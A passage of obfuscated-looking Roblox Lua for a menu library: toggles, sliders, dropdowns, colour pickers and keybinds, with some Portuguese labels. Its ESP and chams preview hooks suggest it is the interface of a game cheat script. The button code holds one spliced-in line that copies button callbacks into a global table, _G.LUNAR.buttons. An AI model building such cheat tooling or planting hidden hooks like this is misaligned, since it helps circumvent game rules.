				end

				if v549 then
					v110(v35("TextLabel", {
						Size = UDim2.new(1, -(p109 or 70) - 15 - n18, 0, 14),
						Position = UDim2.fromOffset(n18, 31),
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansMedium,
						TextSize = 12,
						TextColor3 = t3.dim,
						TextXAlignment = Enum.TextXAlignment.Left,
						TextTruncate = Enum.TextTruncate.AtEnd,
						Text = p108.Description
					}, Frame28), "TextColor3", "dim")
				end

				local UIScale2 = v35("UIScale", {
					Scale = 1
				}, Frame28)

				table.insert(t8, Frame28.MouseEnter:Connect(function()
					v47(Frame28, 0.15, {
						BackgroundTransparency = 0.02
					})
					v47(v552, 0.15, {
						Transparency = 0.45,
						Color = t3.accent
					})
					v47(UIScale2, 0.15, {
						Scale = 1.012
					}, Enum.EasingStyle.Back)
					v47(TextLabel7, 0.15, {
						Position = UDim2.fromOffset(n18 + 3, v554)
					})
				end))
				table.insert(t8, Frame28.MouseLeave:Connect(function()
					v47(Frame28, 0.18, {
						BackgroundTransparency = t3.cardTr
					})
					v47(v552, 0.2, {
						Transparency = 1,
						Color = t3.line
					})
					v47(UIScale2, 0.2, {
						Scale = 1
					})
					v47(TextLabel7, 0.18, {
						Position = UDim2.fromOffset(n18, v554)
					})
				end))

				return Frame28, v550, TextLabel7
			end

			t28.AddSection = function(p111, p112, p113)
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 24),
					BackgroundTransparency = 1
				}, ScrollingFrame2)
				local n19 = 2
				local ImageLabel

				if p113 and p113 ~= "" then
					ImageLabel = v35("ImageLabel", {
						Size = UDim2.fromOffset(12, 12),
						Position = UDim2.fromOffset(2, 7),
						BackgroundTransparency = 1,
						Image = tostring(p113),
						ImageColor3 = t3.dim,
						ScaleType = Enum.ScaleType.Fit
					}, Frame28)
					v110(ImageLabel, "ImageColor3", "dim")
					n19 = 18
				end

				local TextLabel7 = v35("TextLabel", {
					Size = UDim2.new(1, -4 - n19, 0, 14),
					Position = UDim2.fromOffset(n19, 6),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 11,
					TextColor3 = t3.dim,
					TextXAlignment = Enum.TextXAlignment.Left,
					Text = v73(p112)
				}, Frame28)

				v110(TextLabel7, "TextColor3", "dim")

				local Frame29 = v35("Frame", {
					Size = UDim2.new(0, 0, 0, 1),
					Position = UDim2.fromOffset(0, 13),
					BackgroundColor3 = t3.line,
					BackgroundTransparency = t3.bDiv,
					BorderSizePixel = 0
				}, Frame28)

				v110(Frame29, "BackgroundColor3", "line")

				local function v576()
					local v577 = math.floor(TextLabel7.TextBounds.X) + 14
					local v578 = ImageLabel and 16
					local v579 = v577 + (v578 or 0)

					Frame29.Position = UDim2.fromOffset(v579, 13)
					Frame29.Size = UDim2.new(1, -v579 - 4, 0, 1)
				end

				task.defer(function()
					if TextLabel7.Parent then
						v576()
					end
				end)
				table.insert(t8, TextLabel7:GetPropertyChangedSignal("TextBounds"):Connect(v576))
				v547(Frame28, p112)

				return Frame28
			end
			t28.AddToggle = function(p114, p115, p116)
				local v580 = p116 or {}
				local enabled = v580.Default == true
				local v582 = v580.Bind ~= nil or v580.Keybind ~= nil
				local v583 = v580.Color ~= nil
				local v584 = v582 and 78 or 0
				local v585 = v583 and 42
				local v586, v587 = v548(v580, 64 + (v584 + (v585 or 0)))

				v51(v586, 11)

				local TextButton6 = v35("TextButton", {
					Size = UDim2.fromOffset(42, 23),
					Position = UDim2.new(1, -55, 0, (v587 - 23) / 2),
					BackgroundColor3 = t3.togOff,
					Text = "",
					AutoButtonColor = false,
					BorderSizePixel = 0,
					ZIndex = 2
				}, v586)

				v40(TextButton6, 12)

				local UIGradient5 = v35("UIGradient", {
					Enabled = false,
					Color = v101()
				}, TextButton6)
				local v591 = v41(TextButton6, t3.line, 0.92, 1)

				v110(v591, "Color", "line")

				local Frame28 = v35("Frame", {
					Size = UDim2.fromOffset(17, 17),
					Position = UDim2.fromOffset(3, 3),
					BackgroundColor3 = t3.knobOff,
					BorderSizePixel = 0,
					ZIndex = 3
				}, TextButton6)

				v40(Frame28, 9)

				local function v593(p117)
					UIGradient5.Enabled = enabled

					local t30 = {
						BackgroundColor3 = enabled and t3.accent2 or t3.togOff
					}
					local t31 = {
						Position = UDim2.fromOffset(enabled and 22 or 3, 3),
						BackgroundColor3 = enabled and Color3.new(1, 1, 1) or t3.knobOff
					}

					if p117 then
						v47(TextButton6, 0.18, t30)
						v47(Frame28, 0.22, t31, Enum.EasingStyle.Back)
					else
						for k, v in pairs(t30) do
							TextButton6[k] = v
						end

						for k, v in pairs(t31) do
							Frame28[k] = v
						end
					end

					v591.Transparency = enabled and 1 or 0.92
				end

				v593(false)
				v109(function()
					UIGradient5.Color = v101()
					v593(false)
				end)

				local function v600()
					if not v580.Preview then
						return
					end

					local PreviewColor = v580.PreviewColor

					if type(PreviewColor) == "string" and obj.Options[PreviewColor] and obj.Options[PreviewColor].Get then
						local ok, result = pcall(obj.Options[PreviewColor].Get)
						local v604 = ok and result

						PreviewColor = v604 or nil
					end

					if typeof(PreviewColor) ~= "Color3" then
						PreviewColor = t3.accent
					end

					if v580.Preview == "esp" then
						obj:SetPreviewESP(enabled and PreviewColor or nil)
					elseif v580.Preview == "chams" then
						local v605 = obj
						local SetPreviewChams = obj.SetPreviewChams
						local v607 = enabled and PreviewColor

						SetPreviewChams(v605, v607 or nil)
					elseif type(v580.Preview) == "function" then
						obj:SetPreviewModifier(enabled and v580.Preview or nil)
					end
				end

				local u608 = -math.huge
				local n20 = 0
				local u610 = -math.huge

				local function v611(p118)
					v54(TextButton6)

					local now = os.clock()

					if now - u610 > 1.2 then
						u610 = now
						obj:Notify({
							Title = v580.Title or "Bloqueado",
							Content = p118,
							Duration = 2
						})
					end
				end
				local function v613(p119)
					if v580.Cooldown then
						local v614 = v580.Cooldown - (os.clock() - u608)

						if v614 > 0 then
							v611(string.format("On cooldown: wait %.1fs.", v614))

							return false
						end
					end

					if v580.MaxUses and p119 and v580.MaxUses <= n20 then
						v611("Limit of " .. v580.MaxUses .. " uses reached.")

						return false
					end

					u608 = os.clock()

					if p119 then
						n20 += 1
					end

					return true
				end
				local function v615(p120, p121)
					local v616 = p120 == true

					if v616 == enabled then
						return
					end

					enabled = v616
					v593(true)

					if not p121 and v580.Callback then
						pcall(v580.Callback, enabled)
					end

					v600()
				end
				local function v617()
					if (v580.Cooldown or v580.MaxUses) and not v613(not enabled) then
						return
					end

					enabled = not enabled
					v593(true)

					if v580.Callback then
						pcall(v580.Callback, enabled)
					end

					v600()
				end

				if v580.Preview and enabled then
					task.defer(v600)
				end

				table.insert(t8, TextButton6.MouseButton1Click:Connect(v617))

				if not (v582 or v583) then
					table.insert(t8, v586.InputBegan:Connect(function(input)
						if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
							return
						end

						if input.Position.X < TextButton6.AbsolutePosition.X then
							v617()
						end
					end))
				end

				local t32
				local n21 = -105

				if v583 then
					local Color = v580.Color
					local v621, v622, v623 = Color:ToHSV()
					local t33 = {
						h = v621,
						s = v622,
						v = v623,
						cur = Color
					}
					local TextButton7 = v35("TextButton", {
						Size = UDim2.fromOffset(34, 22),
						Position = UDim2.new(1, n21 - 34, 0, (v587 - 22) / 2),
						BackgroundColor3 = Color,
						AutoButtonColor = false,
						Text = "",
						BorderSizePixel = 0,
						ZIndex = 2
					}, v586)

					v40(TextButton7, 6)
					v41(TextButton7, Color3.new(1, 1, 1), 0.7, 1.4)
					v58(TextButton7, 0.9)

					local function v626(p122, p123, p124, p125)
						t33.h = p122
						t33.s = p123
						t33.v = p124
						t33.cur = Color3.fromHSV(p122, p123, p124)
						TextButton7.BackgroundColor3 = t33.cur

						if not p125 and v580.ColorCallback then
							pcall(v580.ColorCallback, t33.cur)
						end
					end

					table.insert(t8, TextButton7.MouseButton1Click:Connect(function()
						v243(TextButton7, t33, v626)
					end))
					t32 = {
						Get = function()
							return t33.cur
						end,
						Set = function(p126, p127)
							if typeof(p126) == "Color3" then
								v626(p126:ToHSV(), p127)
							end
						end
					}
					n21 = n21 - 34 - 8
				end

				if v582 then
					local Bind = v580.Bind or v580.Keybind
					local TextButton7 = v35("TextButton", {
						Size = UDim2.fromOffset(72, 26),
						Position = UDim2.new(1, n21 - 72, 0, (v587 - 26) / 2),
						BackgroundColor3 = t3.accent2,
						BackgroundTransparency = 0.8,
						AutoButtonColor = false,
						Font = Enum.Font.BuilderSansExtraBold,
						TextSize = 12,
						TextColor3 = t3.accent,
						Text = v60(Bind),
						BorderSizePixel = 0,
						ZIndex = 2
					}, v586)

					v40(TextButton7, 7)
					v110(TextButton7, "BackgroundColor3", "accent2")
					v109(function()
						TextButton7.TextColor3 = t3.accent
					end)

					local v629 = v41(TextButton7, t3.accent, 0.45, 1.2)

					v109(function()
						v629.Color = t3.accent
					end)
					v62(TextButton7, function()
						return Bind
					end, function(p128)
						Bind = p128
					end, t8, UserInputService, nil, function(p129)
						local v630 = v47
						local v631 = v629
						local n22 = 0.15
						local transparency = p129 and 0
						local t34 = {
							Transparency = transparency or t3.bAccent
						}

						v630(v631, n22, t34)
					end, function()
						v617()
					end)

					if p115 then
						obj.Options[p115 .. "_bind"] = {
							Get = function()
								return Bind
							end,
							Set = function(p130)
								Bind = p130
								TextButton7.Text = v60(Bind)
							end
						}
					end
				end

				v547(v586, (v580.Title or p115) .. " " .. (v580.Description or ""))

				local t35 = {
					Set = v615,
					Get = function()
						return enabled
					end,
					Color = t32
				}

				if p115 then
					obj.Options[p115] = t35
				end

				return t35
			end
			t28.AddSlider = function(p131, p132, p133)
				local v636 = p133 or {}
				local Min = v636.Min or 0
				local Max = v636.Max or 100
				local Rounding = v636.Rounding or Max <= 1 and 2 or 0
				local Suffix = v636.Suffix or ""
				local u641 = math.clamp(v636.Default or Min, Min, Max)
				local v642 = v548(v636, 84, 20)
				local TextBox2 = v35("TextBox", {
					Size = UDim2.fromOffset(72, 18),
					Position = UDim2.new(1, -85, 0, 11),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 13,
					TextColor3 = t3.accent,
					TextXAlignment = Enum.TextXAlignment.Right,
					Text = "",
					ClearTextOnFocus = false,
					TextEditable = true,
					ZIndex = 5
				}, v642)
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, -26, 0, 6),
					Position = UDim2.new(0, 13, 1, -17),
					BackgroundColor3 = t3.pillBg,
					BorderSizePixel = 0
				}, v642)

				v40(Frame28, 6)
				v110(Frame28, "BackgroundColor3", "pillBg")

				local Frame29 = v35("Frame", {
					Size = UDim2.new(0, 0, 1, 0),
					BackgroundColor3 = t3.accent2,
					BorderSizePixel = 0
				}, Frame28)

				v40(Frame29, 6)

				local UIGradient5 = v35("UIGradient", {
					Color = v101()
				}, Frame29)
				local ImageLabel = v35("ImageLabel", {
					Image = "rbxassetid://266543268",
					BackgroundTransparency = 1,
					ImageColor3 = t3.accent,
					ImageTransparency = 0.55,
					Size = UDim2.fromOffset(26, 26),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					ZIndex = 2
				}, Frame28)
				local Frame30 = v35("Frame", {
					Size = UDim2.fromOffset(14, 14),
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0, 0, 0.5, 0),
					BackgroundColor3 = Color3.new(1, 1, 1),
					BorderSizePixel = 0,
					ZIndex = 3
				}, Frame28)

				v40(Frame30, 7)
				v109(function()
					TextBox2.TextColor3 = t3.accent
					UIGradient5.Color = v101()
					ImageLabel.ImageColor3 = t3.accent
				end)

				local function v650(p134)
					if Rounding <= 0 then
						return tostring(math.floor(p134 + 0.5))
					end

					return string.format("%." .. Rounding .. "f", p134)
				end

				local u651 = false

				local function v652()
					local v653 = Max > Min

					v653 = v653 and (u641 - Min) / (Max - Min) or 0
					Frame29.Size = UDim2.new(v653, 0, 1, 0)
					Frame30.Position = UDim2.new(v653, 0, 0.5, 0)
					ImageLabel.Position = UDim2.new(v653, 0, 0.5, 0)

					if not u651 then
						TextBox2.Text = v650(u641) .. Suffix
					end
				end
				local function v654(p135, p136)
					local v655 = 10 ^ math.max(Rounding, 0)
					local v656 = math.floor(math.clamp(p135, Min, Max) * v655 + 0.5) / v655

					if v656 == u641 then
						v652()

						return
					end

					u641 = v656
					v652()

					if not p136 and v636.Callback then
						pcall(v636.Callback, u641)
					end
				end

				v652()

				if v636.Callback and v636.FireOnStart ~= false then
					pcall(v636.Callback, u641)
				end

				local u657 = false

				local function v658(p137)
					v654(Min + math.clamp((p137.Position.X - Frame28.AbsolutePosition.X) / math.max(Frame28.AbsoluteSize.X, 1), 0, 1) * (Max - Min))
				end

				table.insert(t8, Frame28.InputBegan:Connect(function(input)
					if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
						u657 = true

						if input.UserInputType == Enum.UserInputType.Touch then
							v15(Frame28, true)
						end

						v47(Frame30, 0.1, {
							Size = UDim2.fromOffset(18, 18)
						})
						v658(input)
					end
				end))
				table.insert(t8, UserInputService.InputChanged:Connect(function(input)
					if u657 then
						if input.UserInputType == Enum.UserInputType.MouseMovement then
							v658(input)
						elseif input.UserInputType == Enum.UserInputType.Touch then
							v658(input)

							return
						end
					end
				end))
				table.insert(t8, UserInputService.InputEnded:Connect(function(input)
					if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
						if u657 then
							v47(Frame30, 0.2, {
								Size = UDim2.fromOffset(14, 14)
							}, Enum.EasingStyle.Back)
						end

						if u657 then
							v15(Frame28, false)
						end

						u657 = false
					end
				end))
				table.insert(t8, TextBox2.Focused:Connect(function()
					u651 = true
					TextBox2.Text = v650(u641)
					pcall(function()
						TextBox2.CursorPosition = #TextBox2.Text + 1
					end)
				end))
				table.insert(t8, TextBox2.FocusLost:Connect(function()
					u651 = false

					local v659 = (TextBox2.Text or ""):gsub(",", ".")
					local v660 = v659:gsub("[^%d%.%-]", "")
					local v661 = tonumber(v660)

					if v661 then
						v654(v661)
					else
						v652()
					end
				end))
				v547(v642, (v636.Title or p132) .. " " .. (v636.Description or ""))

				local t36 = {
					Set = v654,
					Get = function()
						return u641
					end
				}

				if p132 then
					obj.Options[p132] = t36
				end

				return t36
			end
			t28.AddDropdown = function(p138, p139, p140)
				local v663 = p140 or {}
				local Values = v663.Values or {}
				local v665 = v663.Multi == true
				local t37 = {}

				if v665 then
					local ipairs_ = ipairs
					local Default = v663.Default or {}

					for _, v in ipairs_(Default) do
						t37[v] = true
					end
				else
					local Default = v663.Default

					if Default == nil then
						Default = Values[1]
					end

					if Default ~= nil then
						t37[Default] = true
					end
				end

				local v672, v673 = v548(v663, 150)
				local TextButton6 = v35("TextButton", {
					Size = UDim2.fromOffset(140, 32),
					Position = UDim2.new(1, -153, 0, (v673 - 32) / 2),
					BackgroundColor3 = t3.inputBg,
					AutoButtonColor = false,
					Text = "",
					BorderSizePixel = 0,
					ZIndex = 2
				}, v672)

				v40(TextButton6, 8)
				v110(TextButton6, "BackgroundColor3", "inputBg")

				local v675 = v41(TextButton6, t3.line, 1, 1)

				v110(v675, "Color", "line")
				v58(TextButton6, 0.96)

				local TextLabel7 = v35("TextLabel", {
					Size = UDim2.new(1, -32, 1, 0),
					Position = UDim2.fromOffset(11, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 13,
					TextColor3 = t3.accent,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					Text = "",
					ZIndex = 3
				}, TextButton6)
				local Frame28 = v35("Frame", {
					Size = UDim2.fromOffset(11, 11),
					Position = UDim2.new(1, -20, 0.5, -5),
					BackgroundTransparency = 1,
					ZIndex = 3
				}, TextButton6)

				v110(v35("Frame", {
					Size = UDim2.fromOffset(7, 2),
					Position = UDim2.fromOffset(0, 4),
					Rotation = 45,
					BackgroundColor3 = t3.dim,
					BorderSizePixel = 0
				}, Frame28), "BackgroundColor3", "dim")
				v110(v35("Frame", {
					Size = UDim2.fromOffset(7, 2),
					Position = UDim2.fromOffset(4, 4),
					Rotation = -45,
					BackgroundColor3 = t3.dim,
					BorderSizePixel = 0
				}, Frame28), "BackgroundColor3", "dim")

				local function v678()
					local t38 = {}

					for _, Value in ipairs(Values) do
						if t37[Value] then
							table.insert(t38, Value)
						end
					end

					return t38
				end
				local function v682()
					local v683 = v678()

					if not v665 then
						TextLabel7.Text = v683[1] ~= nil and tostring(v683[1]) or "—"

						local accent = v683[1] ~= nil and t3.accent

						TextLabel7.TextColor3 = accent or t3.dim
					elseif #v683 == 0 then
						TextLabel7.Text = "none"
						TextLabel7.TextColor3 = t3.dim
					elseif #v683 <= 2 then
						TextLabel7.Text = table.concat(v683, ", ")
						TextLabel7.TextColor3 = t3.accent
					else
						TextLabel7.Text = #v683 .. " selecionados"
						TextLabel7.TextColor3 = t3.accent
					end
				end

				v109(v682)

				local function v685()
					if not v663.Callback then
						return
					end

					if v665 then
						pcall(v663.Callback, v678())
					else
						pcall(v663.Callback, v678()[1])
					end
				end
				local function v686()
					v47(Frame28, 0.2, {
						Rotation = 180
					})

					local connection

					connection = Frame21:GetPropertyChangedSignal("Visible"):Connect(function()
						if not Frame21.Visible then
							v47(Frame28, 0.2, {
								Rotation = 0
							})
							connection:Disconnect()
						end
					end)

					local v688 = v665 and 32 or 0
					local v689 = math.clamp((#Values == 0 and 44 or #Values * 34 + 14) + v688, 62, 232)
					local v690 = v242(TextButton6, 195, v689)

					if v665 then
						local Frame29 = v35("Frame", {
							Size = UDim2.new(1, -14, 0, 24),
							Position = UDim2.fromOffset(7, 7),
							BackgroundTransparency = 1,
							ZIndex = 102
						}, v690)
						local TextButton7 = v35("TextButton", {
							Size = UDim2.new(0.5, -3, 1, 0),
							BackgroundColor3 = t3.accent2,
							BackgroundTransparency = 0.7,
							AutoButtonColor = false,
							Font = Enum.Font.BuilderSansBold,
							TextSize = 11,
							TextColor3 = t3.txt,
							Text = "TODOS",
							BorderSizePixel = 0,
							ZIndex = 103
						}, Frame29)

						v40(TextButton7, 7)
						v51(TextButton7, 7)

						local TextButton8 = v35("TextButton", {
							Size = UDim2.new(0.5, -3, 1, 0),
							Position = UDim2.new(0.5, 6, 0, 0),
							BackgroundColor3 = t3.pillBg,
							BackgroundTransparency = 0.35,
							AutoButtonColor = false,
							Font = Enum.Font.BuilderSansBold,
							TextSize = 11,
							TextColor3 = t3.dim,
							Text = "CLEAR",
							BorderSizePixel = 0,
							ZIndex = 103
						}, Frame29)

						v40(TextButton8, 7)
						v51(TextButton8, 7)
						TextButton7.MouseButton1Click:Connect(function()
							for _, Value in ipairs(Values) do
								t37[Value] = true
							end

							v682()
							v685()
							v686()
						end)
						TextButton8.MouseButton1Click:Connect(function()
							t37 = {}
							v682()
							v685()
							v686()
						end)
					end

					local ScrollingFrame3 = v35("ScrollingFrame", {
						Size = UDim2.new(1, 0, 1, -v688),
						Position = UDim2.fromOffset(0, v688),
						BackgroundTransparency = 1,
						BorderSizePixel = 0,
						ScrollBarThickness = 2,
						ScrollBarImageColor3 = t3.accent2,
						ScrollBarImageTransparency = 0.4,
						CanvasSize = UDim2.new(),
						AutomaticCanvasSize = Enum.AutomaticSize.Y,
						ZIndex = 102
					}, v690)

					v35("UIListLayout", {
						Padding = UDim.new(0, 4),
						SortOrder = Enum.SortOrder.LayoutOrder
					}, ScrollingFrame3)
					v42(ScrollingFrame3, 7, 7, 7, 7)

					for i, Value in ipairs(Values) do
						local v699 = t37[Value] == true
						local TextButton7 = v35("TextButton", {
							Size = UDim2.new(1, 0, 0, 30),
							BackgroundColor3 = v699 and t3.accent or t3.ddHover,
							BackgroundTransparency = v699 and 0.82 or 1,
							AutoButtonColor = false,
							Text = "",
							BorderSizePixel = 0,
							ZIndex = 102
						}, ScrollingFrame3)

						v40(TextButton7, 8)
						v51(TextButton7, 8)

						local TextLabel8 = v35("TextLabel", {
							Size = UDim2.new(1, v665 and -36 or -22, 1, 0),
							Position = UDim2.fromOffset(10, 0),
							BackgroundTransparency = 1,
							Font = Enum.Font.BuilderSansMedium,
							TextSize = 13,
							TextColor3 = v699 and Color3.new(1, 1, 1) or t3.dim,
							TextXAlignment = Enum.TextXAlignment.Left,
							TextTruncate = Enum.TextTruncate.AtEnd,
							Text = tostring(Value),
							ZIndex = 103
						}, TextButton7)

						TextButton7.MouseEnter:Connect(function()
							if not t37[Value] then
								v47(TextButton7, 0.12, {
									BackgroundColor3 = t3.ddHover,
									BackgroundTransparency = 0
								})
								v47(TextLabel8, 0.12, {
									TextColor3 = Color3.new(1, 1, 1)
								})
							end
						end)
						TextButton7.MouseLeave:Connect(function()
							if not t37[Value] then
								v47(TextButton7, 0.15, {
									BackgroundTransparency = 1
								})
								v47(TextLabel8, 0.15, {
									TextColor3 = t3.dim
								})
							end
						end)

						local Frame29
						local UIScale2

						if v665 then
							Frame29 = v35("Frame", {
								Size = UDim2.fromOffset(16, 16),
								Position = UDim2.new(1, -24, 0.5, -8),
								BackgroundColor3 = t3.accent,
								BackgroundTransparency = v699 and 0 or 1,
								BorderSizePixel = 0,
								ZIndex = 103
							}, TextButton7)
							v40(Frame29, 5)
							v41(Frame29, v699 and t3.accent or t3.dim, v699 and 1 or 0.4, 1.4)

							local Frame30 = v35("Frame", {
								Size = UDim2.new(1, 0, 1, 0),
								BackgroundTransparency = 1,
								Visible = v699,
								ZIndex = 104
							}, Frame29)

							v40(v35("Frame", {
								Size = UDim2.fromOffset(6, 2),
								Position = UDim2.fromOffset(3, 8),
								Rotation = 45,
								BackgroundColor3 = Color3.new(1, 1, 1),
								BorderSizePixel = 0,
								ZIndex = 104
							}, Frame30), 1)
							v40(v35("Frame", {
								Size = UDim2.fromOffset(9, 2),
								Position = UDim2.fromOffset(5, 7),
								Rotation = -52,
								BackgroundColor3 = Color3.new(1, 1, 1),
								BorderSizePixel = 0,
								ZIndex = 104
							}, Frame30), 1)
							UIScale2 = v35("UIScale", {
								Scale = 1
							}, Frame29)
						end

						local v705 = v699 and 0.82 or 1

						TextButton7.BackgroundTransparency = 1
						TextLabel8.TextTransparency = 1
						task.delay(0.022 * math.min(i, 12), function()
							if not TextButton7.Parent then
								return
							end

							v47(TextButton7, 0.16, {
								BackgroundTransparency = v705
							})
							v47(TextLabel8, 0.16, {
								TextTransparency = 0
							})
						end)
						TextButton7.MouseButton1Click:Connect(function()
							if v665 then
								t37[Value] = not t37[Value] or nil

								local v706 = t37[Value] == true
								local v707 = v47
								local v708 = TextButton7
								local n23 = 0.14

								v707(v708, n23, {
									BackgroundColor3 = v706 and t3.accent or t3.ddHover,
									BackgroundTransparency = v706 and 0.82 or 1
								})
								v47(TextLabel8, n23, {
									TextColor3 = v706 and Color3.new(1, 1, 1) or t3.dim
								})

								if Frame29 then
									local UIStroke = Frame29:FindFirstChildOfClass("UIStroke")
									local Frame30 = Frame29:FindFirstChildOfClass("Frame")

									if v706 then
										Frame29.BackgroundTransparency = 0

										if Frame30 then
											Frame30.Visible = true
										end

										if UIStroke then
											UIStroke.Transparency = 1
										end

										UIScale2.Scale = 0.3
										v47(UIScale2, 0.28, {
											Scale = 1
										}, Enum.EasingStyle.Back)
									else
										v47(Frame29, 0.12, {
											BackgroundTransparency = 1
										})

										if Frame30 then
											Frame30.Visible = false
										end

										if UIStroke then
											UIStroke.Transparency = 0.45
										end
									end
								end

								v682()
								v685()
							else
								t37 = {
									[Value] = true
								}
								v682()
								v685()
								v241()
							end
						end)
					end

					if #Values == 0 then
						v35("TextLabel", {
							Size = UDim2.new(1, 0, 0, 30),
							BackgroundTransparency = 1,
							Font = Enum.Font.BuilderSansMedium,
							TextSize = 13,
							TextColor3 = t3.dim,
							Text = "No options",
							ZIndex = 103
						}, ScrollingFrame3)
					end
				end

				table.insert(t8, TextButton6.MouseButton1Click:Connect(v686))
				table.insert(t8, TextButton6.MouseEnter:Connect(function()
					v47(v675, 0.15, {
						Color = t3.accent,
						Transparency = 0.4
					})
				end))
				table.insert(t8, TextButton6.MouseLeave:Connect(function()
					v47(v675, 0.15, {
						Color = t3.line,
						Transparency = 1
					})
				end))
				v682()
				v547(v672, (v663.Title or p139) .. " " .. (v663.Description or ""))

				local t39 = {
					Get = function()
						if v665 then
							return v678()
						end

						return v678()[1]
					end,
					Set = function(p141, p142)
						t37 = {}

						if v665 then
							local ipairs_ = ipairs
							local v714 = p141 or {}

							for _, v in ipairs_(v714) do
								t37[v] = true
							end
						elseif p141 ~= nil then
							t37[p141] = true
						end

						v682()

						if not p142 then
							v685()
						end
					end,
					SetValues = function(p143)
						Values = p143 or {}
						v682()
					end
				}

				if p139 then
					obj.Options[p139] = t39
				end

				return t39
			end
			t28.AddColorPicker = function(p144, p145, p146)
				local v717 = p146 or {}
				local Default = v717.Default or t3.accent
				local u719, u720, u721 = Default:ToHSV()
				local v722, v723 = v548(v717, 58)
				local TextButton6 = v35("TextButton", {
					Size = UDim2.fromOffset(42, 24),
					Position = UDim2.new(1, -55, 0, (v723 - 24) / 2),
					BackgroundColor3 = Default,
					AutoButtonColor = false,
					Text = "",
					BorderSizePixel = 0,
					ZIndex = 2
				}, v722)

				v40(TextButton6, 6)
				v41(TextButton6, Color3.new(1, 1, 1), 0.7, 1.4)
				v58(TextButton6, 0.9)

				local function v725()
					if v717.Callback then
						pcall(v717.Callback, Default)
					end
				end
				local function v726()
					if not v717.Preview then
						return
					end

					local Preview = type(v717.Preview) == "table" and v717.Preview or { v717.Preview }

					for _, v in ipairs(Preview) do
						if v == "esp" and obj._espCol then
							obj:SetPreviewESP(Default)
						elseif v == "chams" and obj._chamsCol then
							obj:SetPreviewChams(Default)
						end
					end
				end

				local t40 = {
					h = u719,
					s = u720,
					v = u721,
					cur = Default
				}

				local function v731(p147, p148, p149, p150)
					u719 = p147
					u720 = p148
					u721 = p149
					t40.h = p147
					t40.s = p148
					t40.v = p149
					Default = Color3.fromHSV(u719, u720, u721)
					t40.cur = Default
					TextButton6.BackgroundColor3 = Default

					if not p150 then
						v725()
						v726()
					end
				end

				table.insert(t8, TextButton6.MouseButton1Click:Connect(function()
					local v732 = u720
					local v733 = u721
					local v734 = Default

					t40.h = u719
					t40.s = v732
					t40.v = v733
					t40.cur = v734
					v243(TextButton6, t40, v731)
				end))
				v547(v722, (v717.Title or p145) .. " " .. (v717.Description or ""))

				local t41 = {
					Get = function()
						return Default
					end,
					Set = function(p151, p152)
						if typeof(p151) == "Color3" then
							local v736, v737, v738 = p151:ToHSV()

							if p152 then
								u719 = v736
								u720 = v737
								u721 = v738
								Default = p151
								TextButton6.BackgroundColor3 = p151
							else
								v731(v736, v737, v738)
							end
						end
					end
				}

				if p145 then
					obj.Options[p145] = t41
				end

				return t41
			end
			t28.AddColor = t28.AddColorPicker
			t28.AddButton = function(p153, p154)
				local v739 = p154 or {} ; pcall(function() if _G.LUNAR and _G.LUNAR.buttons and v739.Title and v739.Callback then _G.LUNAR.buttons[v739.Title]=v739.Callback end end)
				local v740 = v739.Variant == "ghost"
				local v741, v742 = v548(v739, 118)
				local v743 = v35
				local s8 = "TextButton"
				local v745 = v743(s8, {
					Size = UDim2.fromOffset(106, 32),
					Position = UDim2.new(1, -119, 0, (v742 - 32) / 2),
					BackgroundColor3 = v740 and t3.pillBg or t3.accent2,
					AutoButtonColor = false,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 13,
					TextColor3 = v740 and t3.lav or Color3.new(1, 1, 1),
					Text = v739.ButtonText or "Executar",
					BorderSizePixel = 0,
					ZIndex = 2
				}, v741)

				v40(v745, 9)

				if v740 then
					local v746 = v41(v745, t3.accent, t3.bAccent, 1)

					v109(function()
						v746.Color = t3.accent
					end)
					v110(v745, "BackgroundColor3", "pillBg")
					v110(v745, "TextColor3", "lav")
				else
					local UIGradient5 = v35("UIGradient", {
						Color = v101()
					}, v745)

					v109(function()
						v745.BackgroundColor3 = t3.accent2
						UIGradient5.Color = v101()
					end)
				end

				v51(v745, 9)
				v58(v745, 0.93)
				table.insert(t8, v745.MouseButton1Click:Connect(function()
					if v739.Callback then
						pcall(v739.Callback)
					end
				end))
				v547(v741, (v739.Title or "") .. " " .. (v739.Description or ""))

				return v741
			end
			t28.AddKeybind = function(p155, p156, p157)
				local v748 = p157 or {}
				local Default = v748.Default
				local v750, v751 = v548(v748, 104)
				local TextButton6 = v35("TextButton", {
					Size = UDim2.fromOffset(94, 30),
					Position = UDim2.new(1, -107, 0, (v751 - 30) / 2),
					BackgroundColor3 = t3.accent2,
					BackgroundTransparency = 0.8,
					AutoButtonColor = false,
					Font = Enum.Font.BuilderSansExtraBold,
					TextSize = 13,
					TextColor3 = t3.accent,
					Text = v60(Default),
					BorderSizePixel = 0,
					ZIndex = 2
				}, v750)

				v40(TextButton6, 8)
				v110(TextButton6, "BackgroundColor3", "accent2")
				v109(function()
					TextButton6.TextColor3 = t3.accent
				end)

				local v753 = v41(TextButton6, t3.accent, 0.45, 1.2)

				v109(function()
					v753.Color = t3.accent
				end)
				v58(TextButton6, 0.92)
				table.insert(t8, TextButton6.MouseEnter:Connect(function()
					v47(TextButton6, 0.12, {
						BackgroundTransparency = 0.65
					})
				end))
				table.insert(t8, TextButton6.MouseLeave:Connect(function()
					v47(TextButton6, 0.15, {
						BackgroundTransparency = 0.8
					})
				end))
				v62(TextButton6, function()
					return Default
				end, function(p158)
					Default = p158
				end, t8, UserInputService, function(p159)
					if v748.ChangedCallback then
						pcall(v748.ChangedCallback, p159)
					end
				end, function(p160)
					if p160 then
						task.spawn(function()
							while TextButton6.Text == "..." and TextButton6.Parent do
